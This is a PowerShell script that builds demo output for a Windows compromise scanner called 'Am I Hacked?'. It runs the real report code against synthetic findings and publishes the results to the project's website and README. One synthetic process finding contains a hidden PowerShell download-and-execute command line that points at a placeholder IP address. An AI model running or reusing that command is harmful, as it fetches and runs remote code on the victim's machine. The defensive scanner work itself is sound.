<#
.SYNOPSIS
    Regenerates the sample output on the website and in the README from a scan of synthetic data.
.DESCRIPTION
    Copies AmIHacked.ps1 and lib\ to a throwaway folder and runs the real orchestrator, report generator and summary
    code there, twice, with:
      - modules\ replaced by small modules that emit fixed, synthetic findings. Their titles, descriptions,
        remediation, rule IDs and MITRE tags are copied from the real modules, so the lines look exactly as a real
        scan prints them.
      - Get-BaselineSnapshot replaced by a synthetic system state, and a synthetic clean baseline pinned by hash.
      - the admin check forced on and the scanner-folder ACL check skipped (the demo folder is not an install).
      - COMPUTERNAME, USERNAME, USERDOMAIN and USERPROFILE set to DESKTOP-DEMO / analyst.
    Nothing about this machine is collected except what the orchestrator itself reads for the report header
    (Windows edition and build, PowerShell version, the time). The demo folder path is shown as
    C:\Program Files\Am-I-Hacked, the install location the README recommends.

    Run 1 (interactive, -Offline, baseline): the console is rendered into site\index.html and assets\demo.svg.
    Run 2 (-CIMode -CompareTo run 1, -ExportSarif): its console, exit code and JSON summary go into site\index.html,
    and its HTML report is copied to site\sample-report.html.
    The rule catalog in site\rules\index.html is rebuilt from docs\RULES.md and each rule's description,
    remediation and ATT&CK tags in the code.

    The timings in the output come from the demo run, which is much faster than a real scan.
.PARAMETER WorkPath
    Throwaway folder for the demo copy. Deleted and recreated on every run. Defaults to a folder under %TEMP%.
.EXAMPLE
    .\scripts\New-DemoOutput.ps1
#>
[CmdletBinding()]
param(
    [string]$WorkPath = (Join-Path ([IO.Path]::GetTempPath()) "aih-demo\Am-I-Hacked")
)

$ErrorActionPreference = "Stop"
$repoRoot = Split-Path $PSScriptRoot -Parent
$shownRoot = "C:\Program Files\Am-I-Hacked"
$utf8Bom = New-Object System.Text.UTF8Encoding $true
$utf8 = New-Object System.Text.UTF8Encoding $false

if ((Split-Path $WorkPath -Leaf) -ne "Am-I-Hacked" -or $WorkPath.TrimEnd('\') -eq $repoRoot.TrimEnd('\')) {
    throw "WorkPath must be a throwaway folder named Am-I-Hacked outside the repository."
}
if (Test-Path -LiteralPath $WorkPath) { Remove-Item -LiteralPath $WorkPath -Recurse -Force }
foreach ($d in "lib", "modules", "reports") { New-Item -ItemType Directory -Path (Join-Path $WorkPath $d) -Force | Out-Null }
Copy-Item -LiteralPath (Join-Path $repoRoot "AmIHacked.ps1") -Destination $WorkPath
Copy-Item -Path (Join-Path $repoRoot "lib\*.ps1") -Destination (Join-Path $WorkPath "lib")

# ── Patch the copy: elevated, no scanner-folder ACL check ────────────────────

$mainPath = Join-Path $WorkPath "AmIHacked.ps1"
$main = [IO.File]::ReadAllText($mainPath)
$main = [regex]::Replace($main, '\$runningElevated = \(\[Security\.Principal\.WindowsPrincipal\][\s\S]*?Administrator\r?\n\)', '$runningElevated = $true')
$main = [regex]::Replace($main, 'if \(\$runningElevated\) \{(\r?\n\s+\$codePaths)', 'if ($false) {$1')
if ($main -notmatch '\$runningElevated = \$true' -or $main -notmatch 'if \(\$false\) \{') {
    throw "Could not patch the demo copy of AmIHacked.ps1: the admin check changed. Update the patterns in this script."
}
[IO.File]::WriteAllText($mainPath, $main, $utf8Bom)

$snapshotOverride = @'

# ── Demo only: synthetic system state for the baseline comparison ──
function Get-BaselineSnapshot {
    $tasks = @(
        @{ Name = "OneDrive Standalone Update Task"; Path = "\"; Actions = @(@{ Execute = "%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe"; Arguments = "/reporting" }) }
        @{ Name = "ScheduledDefrag"; Path = "\Microsoft\Windows\Defrag\"; Actions = @(@{ Execute = "%windir%\system32\defrag.exe"; Arguments = "-c -h -o -$" }) }
    )
    $exclusions = @{ Paths = @(); Processes = @(); Extensions = @() }
    if ($env:AIH_DEMO_STAGE -ne "baseline") {
        $tasks += @{ Name = "UpdateCheck"; Path = "\Microsoft\Windows\"; Actions = @(@{ Execute = "C:\Users\Public\Libraries\updchk.exe"; Arguments = "-q" }) }
        $exclusions.Paths = @("C:\Users\Public\Libraries")
    }
    return @{
        ListeningPorts     = @(@{ Port = 135; Address = "0.0.0.0"; PID = 1024 }, @{ Port = 445; Address = "0.0.0.0"; PID = 4 })
        Services           = @(@{ Name = "Spooler"; DisplayName = "Print Spooler"; Path = "C:\Windows\System32\spoolsv.exe"; Account = "LocalSystem"; StartMode = "Auto" })
        RunKeys            = @(@{ Key = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"; Name = "OneDrive"; Value = '"C:\Users\analyst\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background' })
        RunKeyPaths        = @($script:RunKeyPaths)
        LocalAccounts      = @(
            @{ Name = "Administrator"; Enabled = $false; SID = "S-1-5-21-1000000000-1000000000-1000000000-500" }
            @{ Name = "analyst"; Enabled = $true; SID = "S-1-5-21-1000000000-1000000000-1000000000-1001" }
        )
        ScheduledTasks     = $tasks
        DefenderExclusions = $exclusions
        AdminGroupMembers  = @("S-1-5-21-1000000000-1000000000-1000000000-500", "S-1-5-21-1000000000-1000000000-1000000000-1001")
        StartupItems       = @()
        RootCertificates   = @()
        IfeoDebuggers      = @()
        WmiSubscriptions   = @()
    }
}
'@
[IO.File]::AppendAllText((Join-Path $WorkPath "lib\Helpers.ps1"), $snapshotOverride, $utf8Bom)

# ── Synthetic modules (text copied from the real modules) ────────────────────

$demoModules = [ordered]@{
"Accounts" = @'
<# MODULE
Name: Accounts
Description: Account & Authentication
Category: Security
Author: Am I Hacked Project
#>
function Invoke-AccountsChecks {
    Add-Finding -Severity "INFO" -Category "Account" -RuleId "AIH-ACCT-ADMIN-GROUP" `
        -Title "Admin Group: 2 members" `
        -Description "Local Administrators group contains 2 member(s): DESKTOP-DEMO\Administrator, DESKTOP-DEMO\analyst" `
        -Details @{ Members = @("DESKTOP-DEMO\Administrator", "DESKTOP-DEMO\analyst") }
    Add-Finding -Severity "INFO" -Category "Account" -RuleId "AIH-ACCT-LSA-PROTECTION" `
        -Title "LSA Protection Not Enabled" `
        -Description "LSASS process protection (RunAsPPL) is not enabled. This makes it easier for attackers to dump credentials from memory." `
        -Remediation "Enable LSA Protection: Set registry HKLM\SYSTEM\CurrentControlSet\Control\Lsa\RunAsPPL to 1 and reboot." `
        -MITRE @("T1003.001")
}
'@
"DefenseEvasion" = @'
<# MODULE
Name: DefenseEvasion
Description: Defense Evasion & Anti-Forensics
Category: Security
Author: Am I Hacked Project
#>
function Invoke-DefenseEvasionChecks {
    Add-Finding -Severity "WARNING" -Category "DefenseEvasion" -RuleId "AIH-DE-TAMPER-PROTECTION" `
        -Title "Tamper Protection Not Fully Enabled" `
        -Description "Windows Defender Tamper Protection is not in the expected state (Value: 4, Expected: 5). This makes it easier for malware to disable Defender." `
        -Remediation "Enable Tamper Protection through Windows Security > Virus & threat protection settings." `
        -MITRE @("T1562.001")
}
'@
"FileSystem" = @'
<# MODULE
Name: FileSystem
Description: File System Red Flags
Category: Security
Author: Am I Hacked Project
#>
function Invoke-FileSystemChecks {
    $key = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
    $value = '"C:\Users\analyst\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background'
    Add-Finding -Severity "INFO" -Category "FileSystem" -RuleId "AIH-FS-AUTORUN" -Key "$key\OneDrive" `
        -Title "Autorun Entry: OneDrive" `
        -Description "Autorun at '$key': 'OneDrive' = '$value'" `
        -Details @{ RegistryKey = $key; EntryName = "OneDrive"; Value = $value } `
        -MITRE @("T1547.001")
    $path = "C:\Users\Public\Libraries"
    Add-Finding -Severity "WARNING" -Category "FileSystem" -RuleId "AIH-FS-DEFENDER-EXCLUSION-PATH" -Key "$path" `
        -Title "Defender Exclusion (Path): $path" `
        -Description "Windows Defender is configured to exclude path '$path' from scanning. Attackers commonly add exclusions to hide malware." `
        -Remediation "If you didn't add this exclusion, remove it: Remove-MpPreference -ExclusionPath $(ConvertTo-PSLiteral $path)" `
        -Details @{ ExclusionType = "Path"; Value = $path } `
        -MITRE @("T1562.001")
}
'@
"Network" = @'
<# MODULE
Name: Network
Description: Network Indicators
Category: Security
Author: Am I Hacked Project
#>
function Invoke-NetworkChecks {
    Add-Finding -Severity "CRITICAL" -Category "Network" -RuleId "AIH-NET-UNUSUAL-LISTENER" -Key "4444|powershell.exe" `
        -Title "Unusual Listening Port: 4444 (powershell.exe)" `
        -Description "Process 'powershell.exe' (PID: 7312) is listening on port 4444 on network-reachable addresses (0.0.0.0). The port is not in the common/trusted list, or the program using it is not a signed system or installed program." `
        -Remediation "Verify this listener is expected. If you don't recognize the process or port, investigate further. Use 'netstat -ano | findstr 4444' for details." `
        -Details @{ Port = 4444; Process = "powershell.exe"; PID = 7312; LocalAddresses = "0.0.0.0"; ProcessPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" } `
        -MITRE @("T1571")
    if ($env:AIH_DEMO_STAGE -ne "second") {
        Add-Finding -Severity "WARNING" -Category "Network" -RuleId "AIH-NET-SYSTEM-PROXY" -Key "127.0.0.1:8899" `
            -Title "System Proxy Enabled: 127.0.0.1:8899" `
            -Description "A system-wide proxy is configured: '127.0.0.1:8899'. If you didn't set this, malware may be intercepting your traffic." `
            -Remediation "If you didn't configure this proxy, disable it: Settings > Network > Proxy. Then investigate how it was enabled." `
            -Details @{ ProxyServer = "127.0.0.1:8899"; ProxyOverride = "<local>"; AutoConfigURL = $null } `
            -MITRE @("T1090")
    }
}
'@
"Processes" = @'
<# MODULE
Name: Processes
Description: Process & Service Analysis
Category: Security
Author: Am I Hacked Project
#>
function Invoke-ProcessesChecks {
    Add-Finding -Severity "CRITICAL" -Category "Process" -RuleId "AIH-PROC-SUSPICIOUS-CHAIN" -Key "WINWORD.EXE|powershell.exe" `
        -Title "Suspicious Process Chain: WINWORD.EXE → powershell.exe" `
        -Description "Detected 'WINWORD.EXE' (PID: 5120) spawning 'powershell.exe' (PID: 7312). This is a common technique used by macro-based malware and document exploits." `
        -Remediation "This is a strong indicator of compromise. Immediately investigate: 1) Check if you opened a suspicious document, 2) Kill the child process, 3) Run a full antivirus scan, 4) Check for persistence mechanisms." `
        -Details @{
            ParentName = "WINWORD.EXE"; ParentPID = 5120; ParentPath = "C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
            ChildName = "powershell.exe"; ChildPID = 7312; ChildPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
            ChildCommandLine = "powershell.exe -nop -w hidden -c IEX ((New-Object Net.WebClient).DownloadString('http://203.0.113.24/a'))"
        } `
        -MITRE @("T1059.001", "T1204.002")
    if ($env:AIH_DEMO_STAGE -eq "second") {
        $exe = "C:\Users\analyst\AppData\Local\Temp\svc_upd.exe"
        Add-Finding -Severity "CRITICAL" -Category "Process" -RuleId "AIH-PROC-RUNNING-FROM-TEMP" -Key $exe `
            -Title "UNSIGNED Process in Temp: svc_upd.exe" `
            -Description "Process 'svc_upd.exe' (PID: 8840) is executing from a temporary directory: '$exe'. Legitimate software rarely runs from temp folders." `
            -Remediation "Investigate this executable. Check its hash on VirusTotal. If you didn't intentionally run it, terminate the process and delete the file." `
            -Details @{ PID = 8840; Path = $exe; CommandLine = "svc_upd.exe"; TempDir = "C:\Users\analyst\AppData\Local\Temp"; SignatureStatus = "NotSigned"; VersionInfo = $null } `
            -MITRE @("T1204.002")
    }
}
'@
}
foreach ($name in $demoModules.Keys) {
    [IO.File]::WriteAllText((Join-Path $WorkPath "modules\Check-$name.ps1"), $demoModules[$name], $utf8Bom)
}

# ── Synthetic clean baseline, 31 days old, pinned by hash ────────────────────

$reportsDir = Join-Path $WorkPath "reports"
$baselinePath = Join-Path $reportsDir "baseline_clean.json"
$created = (Get-Date).Date.AddDays(-31).AddHours(9).AddMinutes(12)
$baselineScript = @"
`$env:AIH_DEMO_STAGE = 'baseline'
. '$WorkPath\lib\Helpers.ps1'
`$script:RunKeyPaths = @()
`$b = Get-BaselineSnapshot
`$b.Timestamp = '$($created.ToString("o"))'; `$b.Verdict = 'CLEAN'; `$b.Version = '0.7.2'
[IO.File]::WriteAllText('$baselinePath', (`$b | ConvertTo-Json -Depth 5))
"@
$hostExe = (Get-Process -Id $PID).Path
$tmpScript = Join-Path $WorkPath "_baseline.ps1"
[IO.File]::WriteAllText($tmpScript, $baselineScript, $utf8Bom)
& $hostExe -NoProfile -ExecutionPolicy Bypass -File $tmpScript
(Get-Item -LiteralPath $baselinePath).LastWriteTime = $created
$baselineHash = (Get-FileHash -LiteralPath $baselinePath -Algorithm SHA256).Hash

# ── Run the scanner and record every Write-Host segment ──────────────────────

function Invoke-DemoScan {
    param([string]$Stage, [string]$ScanArgs, [string]$Name)
    $outFile = Join-Path $WorkPath "_$Name.json"
    $run = @"
`$env:COMPUTERNAME = 'DESKTOP-DEMO'; `$env:USERNAME = 'analyst'; `$env:USERDOMAIN = 'DESKTOP-DEMO'; `$env:USERPROFILE = 'C:\Users\analyst'
`$env:AIH_DEMO_STAGE = '$Stage'
`$global:AihSegments = [System.Collections.Generic.List[object]]::new()
function global:Write-Host {
    param([Parameter(Position = 0, ValueFromRemainingArguments = `$true)]`$Object, [ConsoleColor]`$ForegroundColor = [ConsoleColor]::Gray, [switch]`$NoNewline, `$BackgroundColor, `$Separator)
    `$global:AihSegments.Add([PSCustomObject]@{ t = ((@(`$Object) | ForEach-Object { "`$_" }) -join ' '); c = "`$ForegroundColor"; n = [bool]`$NoNewline })
}
function global:Start-Process { }
function global:Get-CimInstance {
    param([Parameter(Position = 0)][string]`$ClassName, [int]`$OperationTimeoutSec)
    if (`$ClassName -eq 'Win32_OperatingSystem') { return [PSCustomObject]@{ Caption = 'Microsoft Windows 11 Pro'; BuildNumber = '26100'; LastBootUpTime = (Get-Date).Date.AddHours(8) } }
    CimCmdlets\Get-CimInstance @PSBoundParameters
}
`$stdout = & '$WorkPath\AmIHacked.ps1' $ScanArgs
foreach (`$line in @(`$stdout)) { `$global:AihSegments.Add([PSCustomObject]@{ t = "`$line"; c = 'Gray'; n = `$false }) }
`$result = [PSCustomObject]@{ exitCode = `$LASTEXITCODE; segments = `$global:AihSegments }
[IO.File]::WriteAllText('$outFile', (`$result | ConvertTo-Json -Depth 4))
"@
    $tmp = Join-Path $WorkPath "_run_$Name.ps1"
    [IO.File]::WriteAllText($tmp, $run, $utf8Bom)
    & $hostExe -NoProfile -ExecutionPolicy Bypass -File $tmp
    return ([IO.File]::ReadAllText($outFile) | ConvertFrom-Json)
}

$first = Invoke-DemoScan -Stage "first" -Name "first" -ScanArgs "-Offline -ExportJson -BaselinePath '$baselinePath' -BaselineHash $baselineHash"
$firstJson = Get-ChildItem -LiteralPath $reportsDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Sort-Object LastWriteTime | Select-Object -Last 1
Start-Sleep -Seconds 1   # report file names carry the second they were created
$second = Invoke-DemoScan -Stage "second" -Name "second" -ScanArgs "-CIMode -Offline -ExportJson -ExportSarif -BaselinePath '$baselinePath' -BaselineHash $baselineHash -CompareTo '$($firstJson.FullName)'"
$secondReport = Get-ChildItem -LiteralPath $reportsDir -Filter "AmIHacked_*.html" | Sort-Object LastWriteTime | Select-Object -Last 1
# A demo module that crashes (for example by calling a helper that is not in lib\) must not end up on the site
foreach ($json in Get-ChildItem -LiteralPath $reportsDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' }) {
    $errors = @(([IO.File]::ReadAllText($json.FullName) | ConvertFrom-Json).CheckErrors)
    if ($errors.Count) { throw "A demo scan had check errors; nothing was published: $($errors | ConvertTo-Json -Compress -Depth 3)" }
}

# ── Turn segments into lines ─────────────────────────────────────────────────

function ConvertTo-DemoLines {
    param($Segments)
    $lines = New-Object System.Collections.Generic.List[object]
    $current = New-Object System.Collections.Generic.List[object]
    foreach ($s in $Segments) {
        # Plain paths, and the JSON-escaped ones in the CI summary line
        $text = "$($s.t)".Replace($WorkPath, $shownRoot).Replace($WorkPath.Replace("\", "\\"), $shownRoot.Replace("\", "\\"))
        if ($text -ne "") { $current.Add([PSCustomObject]@{ Text = $text; Color = "$($s.c)" }) }
        if (-not $s.n) { $lines.Add(@($current.ToArray())); $current.Clear() }
    }
    if ($current.Count -gt 0) { $lines.Add(@($current.ToArray())) }
    $all = @($lines.ToArray())
    $start = 0; $end = $all.Count - 1
    while ($start -le $end -and (($all[$start] | ForEach-Object { $_.Text }) -join "").Trim() -eq "") { $start++ }
    while ($end -ge $start -and (($all[$end] | ForEach-Object { $_.Text }) -join "").Trim() -eq "") { $end-- }
    if ($end -lt $start) { return ,@() }
    return ,@($all[$start..$end])
}

function ConvertTo-DemoHtml {
    param($Lines)
    $out = foreach ($line in $Lines) {
        (@($line) | ForEach-Object {
            $t = [System.Net.WebUtility]::HtmlEncode($_.Text)
            if ($_.Color -eq "Gray") { $t } else { "<span class=`"c-$($_.Color.ToLowerInvariant())`">$t</span>" }
        }) -join ""
    }
    return ($out -join "`n")
}

$firstLines = ConvertTo-DemoLines $first.segments
$secondLines = ConvertTo-DemoLines $second.segments

# ── Rule catalog for site\rules\: docs\RULES.md joined with each rule's text and ATT&CK tags from the code ──

function Get-TemplateText {
    <# The text of a string argument, with every $variable / $(expression) shown as an ellipsis. #>
    param($Node)
    if ($Node -is [System.Management.Automation.Language.StringConstantExpressionAst]) { return $Node.Value }
    if ($Node -is [System.Management.Automation.Language.ExpandableStringExpressionAst]) {
        $text = $Node.Extent.Text.Substring(1, $Node.Extent.Text.Length - 2)
        foreach ($nested in @($Node.NestedExpressions | Sort-Object { $_.Extent.StartOffset } -Descending)) {
            $start = $nested.Extent.StartOffset - $Node.Extent.StartOffset - 1
            $text = $text.Remove($start, $nested.Extent.EndOffset - $nested.Extent.StartOffset).Insert($start, [string][char]0x2026)
        }
        # Optional parts written as several expressions in a row read as one gap
        $gap = [string][char]0x2026
        return (($text -replace '`(.)', '$1') -replace "$gap(\.?\s?$gap)+", $gap)
    }
    return $null
}

$codeRules = @{}
$codeFiles = @(Get-Item (Join-Path $repoRoot "AmIHacked.ps1")) + @(Get-ChildItem (Join-Path $repoRoot "lib"), (Join-Path $repoRoot "modules") -Filter "*.ps1")
foreach ($file in $codeFiles) {
    $tokens = $null; $parseErrors = $null
    $ast = [System.Management.Automation.Language.Parser]::ParseFile($file.FullName, [ref]$tokens, [ref]$parseErrors)
    $calls = $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq "Add-Finding" }, $true)
    foreach ($call in $calls) {
        $values = @{}
        $elements = $call.CommandElements
        for ($i = 1; $i -lt $elements.Count - 1; $i++) {
            if ($elements[$i] -is [System.Management.Automation.Language.CommandParameterAst]) { $values[$elements[$i].ParameterName] = $elements[$i + 1] }
        }
        if (-not $values["RuleId"]) { continue }
        $id = Get-TemplateText $values["RuleId"]
        if (-not $codeRules.ContainsKey($id)) {
            $codeRules[$id] = [PSCustomObject]@{ Description = $null; Remediation = $null; Mitre = New-Object System.Collections.Generic.SortedSet[string] }
        }
        $entry = $codeRules[$id]
        if (-not $entry.Description -and $values["Description"]) { $entry.Description = Get-TemplateText $values["Description"] }
        if (-not $entry.Remediation -and $values["Remediation"]) { $entry.Remediation = Get-TemplateText $values["Remediation"] }
        if ($values["MITRE"]) {
            foreach ($t in $values["MITRE"].FindAll({ param($n) $n -is [System.Management.Automation.Language.StringConstantExpressionAst] }, $true)) {
                if ($t.Value -match '^T\d{4}(\.\d{3})?$') { [void]$entry.Mitre.Add($t.Value) }
            }
        }
    }
}

$catalog = New-Object System.Collections.Generic.List[object]
$module = ""
foreach ($line in [IO.File]::ReadAllLines((Join-Path $repoRoot "docs\RULES.md"))) {
    if ($line -match '^## (.+)$') { $module = $Matches[1].Trim(); continue }
    if ($line -notmatch '^\| `AIH-') { continue }
    $cells = @([regex]::Split($line.Trim().Trim('|'), '(?<!\\)\|') | ForEach-Object { $_.Trim().Replace('\|', '|') })
    $id = $cells[0].Trim('`')
    $code = $codeRules[$id]
    if (-not $code) { throw "docs\RULES.md lists $id, but no Add-Finding call uses it." }
    $catalog.Add([ordered]@{
        id = $id; severity = $cells[1]; title = $cells[2]; key = $(if ($cells.Count -gt 3) { $cells[3] } else { "" })
        module = $module; description = $code.Description; remediation = $code.Remediation; mitre = @($code.Mitre)
    })
}

# ── Website: replace the marked regions of the site's pages ──────────────────

function Set-SiteRegion {
    param([string]$Text, [string]$Name, [string]$Value, [string]$File)
    $pattern = "(<!--demo:$Name-->)[\s\S]*?(<!--/demo:$Name-->)"
    if ($Text -notmatch $pattern) { throw "$File has no <!--demo:$Name--> region." }
    return [regex]::Replace($Text, $pattern, { param($m) $m.Groups[1].Value + $Value + $m.Groups[2].Value })
}

function ConvertTo-ScriptJson {
    <# JSON that is safe inside a <script> element. #>
    param($Value)
    return ($Value | ConvertTo-Json -Depth 6 -Compress).Replace("<", "\u003c").Replace(">", "\u003e").Replace("&", "\u0026")
}

$firstFindings = @(([IO.File]::ReadAllText($firstJson.FullName) | ConvertFrom-Json).Findings | ForEach-Object {
    [ordered]@{ title = "$($_.Title)"; ruleId = "$($_.RuleId)"; severity = "$($_.Severity)"; description = "$($_.Description)"; remediation = "$($_.Remediation)"; mitre = @($_.MITRE) }
})
$shortHash = $baselineHash.Substring(0, 8)
$pages = [ordered]@{
    "site\index.html" = [ordered]@{
        "console"       = ConvertTo-DemoHtml $firstLines
        "console-ci"    = ConvertTo-DemoHtml $secondLines
        "ci-exit"       = "$($second.exitCode)"
        "findings"      = ConvertTo-ScriptJson $firstFindings
        "rule-count"    = "$($catalog.Count)"
    }
    "site\rules\index.html" = [ordered]@{
        "rules"         = ConvertTo-ScriptJson $catalog.ToArray()
        "rule-count"    = "$($catalog.Count)"
    }
}
$output = [ordered]@{}
foreach ($page in $pages.Keys) {
    $path = Join-Path $repoRoot $page
    $text = [IO.File]::ReadAllText($path)
    foreach ($r in $pages[$page].Keys) { $text = Set-SiteRegion -Text $text -Name $r -Value $pages[$page][$r] -File $page }
    $output[$path] = $text
}
$realNames = @($env:USERNAME, $env:COMPUTERNAME) | Where-Object { $_ -and $_.Length -ge 3 }
foreach ($text in @($output.Values) + @([IO.File]::ReadAllText($secondReport.FullName))) {
    foreach ($n in $realNames) {
        if ($text.IndexOf($n, [StringComparison]::OrdinalIgnoreCase) -ge 0) { throw "Demo output contains this machine's name '$n'; nothing was published. Check the demo patches." }
    }
}
foreach ($path in $output.Keys) { [IO.File]::WriteAllText($path, $output[$path], $utf8) }
Copy-Item -LiteralPath $secondReport.FullName -Destination (Join-Path $repoRoot "site\sample-report.html") -Force

# ── README: assets\demo.svg, an animated replay of run 1 ─────────────────────

$palette = @{
    Gray = "#B1BAC4"; White = "#E6EDF3"; DarkGray = "#6E7681"; Cyan = "#56D4DD"; DarkCyan = "#2AA1B3"
    Green = "#3FB950"; DarkGreen = "#2EA043"; Yellow = "#E3B341"; DarkYellow = "#D29922"; Red = "#F85149"; DarkRed = "#B62324"
}
$prompt = "PS $shownRoot> "
$command = ".\AmIHacked.ps1 -Offline -BaselineHash $shortHash" + [char]0x2026
$svgLines = @(, @([PSCustomObject]@{ Text = $prompt; Color = "Prompt" }, [PSCustomObject]@{ Text = $command; Color = "White" })) + @(, @()) + $firstLines
$perPage = 29
$pages = [math]::Ceiling($svgLines.Count / $perPage)
$lineStep = 0.12; $pageHold = 3.5; $typeTime = 1.6
$pageStart = @(); $t = 0.0
for ($p = 0; $p -lt $pages; $p++) {
    $pageStart += $t
    $count = [math]::Min($perPage, $svgLines.Count - $p * $perPage)
    $t += $count * $lineStep + $pageHold + $(if ($p -eq 0) { $typeTime } else { 0 })
}
$total = [math]::Round($t, 2)
$ci = [Globalization.CultureInfo]::InvariantCulture
function Format-KeyTime { param([double]$Seconds) ($Seconds / $total).ToString("0.0000", $ci) }

$sb = New-Object System.Text.StringBuilder
$crit = @($firstLines | Where-Object { ((@($_) | ForEach-Object { $_.Text }) -join "") -match '\[!!!\] CRITICAL' }).Count
$warn = @($firstLines | Where-Object { ((@($_) | ForEach-Object { $_.Text }) -join "") -match '\[ ! \] WARNING' }).Count
$info = @($firstLines | Where-Object { ((@($_) | ForEach-Object { $_.Text }) -join "") -match '\[ i \] INFO' }).Count
$label = "Am I Hacked? 0.7.2 running in PowerShell with -Offline and a pinned baseline. The baseline comparison flags a new scheduled task and a new Defender exclusion; the modules find PowerShell listening on port 4444 and Word starting PowerShell. Verdict: COMPROMISED, $crit critical, $warn warnings, $info info. Synthetic findings."
$height = 46 + $perPage * 18 + 14
[void]$sb.AppendLine("<svg xmlns=`"http://www.w3.org/2000/svg`" width=`"860`" height=`"$height`" viewBox=`"0 0 860 $height`" role=`"img`" aria-label=`"$([System.Net.WebUtility]::HtmlEncode($label))`">")
$typeEnd = Format-KeyTime $typeTime
[void]$sb.AppendLine("<defs><clipPath id=`"type0`"><rect x=`"0`" y=`"46`" height=`"20`" width=`"$(20 + $prompt.Length * 7.8)`"><animate attributeName=`"width`" values=`"$(20 + $prompt.Length * 7.8);$(20 + $prompt.Length * 7.8);860;860`" keyTimes=`"0;0.0050;$typeEnd;1`" dur=`"$($total)s`" repeatCount=`"indefinite`"/></rect></clipPath></defs>")
[void]$sb.AppendLine("<rect width=`"860`" height=`"$height`" rx=`"12`" fill=`"#0D1117`"/>")
[void]$sb.AppendLine("<path d=`"M0 12a12 12 0 0 1 12-12h836a12 12 0 0 1 12 12v24H0z`" fill=`"#161B22`"/>")
[void]$sb.AppendLine("<circle cx=`"24`" cy=`"18`" r=`"5.5`" fill=`"#F85149`"/><circle cx=`"42`" cy=`"18`" r=`"5.5`" fill=`"#E3B341`"/><circle cx=`"60`" cy=`"18`" r=`"5.5`" fill=`"#3FB950`"/>")
[void]$sb.AppendLine("<text x=`"430`" y=`"22`" text-anchor=`"middle`" fill=`"#6E7681`" font-family=`"ui-sans-serif, -apple-system, 'Segoe UI', Helvetica, Arial, sans-serif`" font-size=`"12`" font-weight=`"600`">Administrator: Windows PowerShell $([char]0x00B7) sample run, synthetic findings</text>")
[void]$sb.AppendLine("<g font-family=`"ui-monospace, SFMono-Regular, 'Cascadia Mono', Consolas, 'Liberation Mono', Menlo, monospace`" font-size=`"13`">")
for ($i = 0; $i -lt $svgLines.Count; $i++) {
    $p = [math]::Floor($i / $perPage)
    $row = $i % $perPage
    $show = $pageStart[$p] + $row * $lineStep + $(if ($p -eq 0 -and $i -gt 0) { $typeTime } else { 0 })
    $hide = if ($p -lt $pages - 1) { $pageStart[$p + 1] } else { $total }
    $y = 60 + $row * 18
    $spans = foreach ($seg in @($svgLines[$i])) {
        $fill = if ($seg.Color -eq "Prompt") { "#7EE787" } elseif ($palette.ContainsKey($seg.Color)) { $palette[$seg.Color] } else { $palette.Gray }
        "<tspan fill=`"$fill`">$([System.Net.WebUtility]::HtmlEncode($seg.Text))</tspan>"
    }
    $text = "<text x=`"20`" y=`"$y`" xml:space=`"preserve`">$($spans -join '')</text>"
    if ($i -eq 0) { $text = "<g clip-path=`"url(#type0)`">$text</g>" }
    $hideKey = if ($hide -ge $total) { "1.0000" } else { Format-KeyTime $hide }
    [void]$sb.AppendLine("<g opacity=`"0`"><animate attributeName=`"opacity`" values=`"0;1;0;0`" keyTimes=`"0;$(Format-KeyTime $show);$hideKey;1`" dur=`"$($total)s`" repeatCount=`"indefinite`" calcMode=`"discrete`"/>$text</g>")
}
[void]$sb.AppendLine("</g>")
[void]$sb.AppendLine("</svg>")
[IO.File]::WriteAllText((Join-Path $repoRoot "assets\demo.svg"), $sb.ToString().Replace("`r`n", "`n"), $utf8)

Remove-Item -LiteralPath $WorkPath -Recurse -Force
Write-Host "Run 1: $($firstLines.Count) lines ($crit critical, $warn warnings, $info info). Run 2: exit code $($second.exitCode)."
Write-Host "Updated site\index.html, site\rules\index.html ($($catalog.Count) rules), site\sample-report.html and assets\demo.svg. Baseline SHA-256 $baselineHash."
